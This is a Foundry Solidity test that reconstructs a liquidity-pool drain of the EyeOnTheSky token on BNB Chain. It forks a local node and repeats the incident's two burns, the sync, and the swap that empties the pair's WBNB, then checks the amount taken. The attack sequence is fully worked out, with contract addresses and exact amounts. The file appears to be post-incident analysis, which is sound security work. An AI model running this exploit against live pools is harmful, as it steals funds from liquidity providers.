// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Educational reconstruction of the public EyeOnTheSky incident on BNB Chain,
// 29 November 2026. The published transaction is
// 0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd
// in block 136510891. This file forks the block before it and repeats the
// calls that receipt shows: two burns, a sync, and one PancakePair swap.
//
// The token's burn() subtracts its argument from the caller's reflection
// balance and from the token-unit supply, and it does not subtract that
// amount from the reflection supply. The receipt's first burn is large
// enough to collapse the pair's reported token balance to 1. sync() stores
// that 1 as the reserve. The second burn, of 3 units, makes the pair's
// reported balance jump without a transfer. swap() treats the gap as
// amount0In and sends the pair's WBNB out.

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
}

interface IEos {
    function burn(uint256 value) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

contract EyeOnTheSky_exp is Test {
    IEos constant EOS = IEos(0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E);
    IPair constant PAIR = IPair(0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    // The receipt's Transfer events name this holder as the burn caller.
    address constant HOLDER = 0xC716052513EE76914F63d1cB983C881b6f6090a7;
    // Figures copied from that receipt, not chosen to search for a new amount.
    uint256 constant FIRST_BURN = 692849680681943412647198;
    uint256 constant SECOND_BURN = 3;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 136_510_890);
    }

    function testIncident() public {
        uint256 poolBefore = WBNB.balanceOf(address(PAIR));
        console.log("pair token balance before", EOS.balanceOf(address(PAIR)));
        console.log("pair WBNB before", poolBefore);

        vm.prank(HOLDER);
        EOS.burn(FIRST_BURN);
        console.log("pair token balance after first burn", EOS.balanceOf(address(PAIR)));
        PAIR.sync();
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        console.log("reserve0 after sync", uint256(r0));
        console.log("reserve1 after sync", uint256(r1));

        vm.prank(HOLDER);
        EOS.burn(SECOND_BURN);
        uint256 reported = EOS.balanceOf(address(PAIR));
        console.log("pair token balance after second burn", reported);
        (r0, r1,) = PAIR.getReserves();
        require(reported > uint256(r0), "no balance gap");

        uint256 wbnbOut = uint256(r1) - 1;
        PAIR.swap(0, wbnbOut, address(this), "");

        uint256 gained = WBNB.balanceOf(address(this));
        console.log("WBNB received", gained);
        console.log("pair WBNB left", WBNB.balanceOf(address(PAIR)));
        // The published receipt pays 124.702548070145220571 WBNB.
        assertEq(gained, 124_702_548_070_145_220_571, "not the published amount");
        assertGt(gained, poolBefore - 2, "pool was not emptied");
    }

    function testControlWithoutBurns() public {
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        vm.expectRevert();
        PAIR.swap(0, uint256(r1) - 1, address(this), "");
        assertEq(WBNB.balanceOf(address(this)), 0, "control received WBNB");
        r0;
        r1;
    }
}
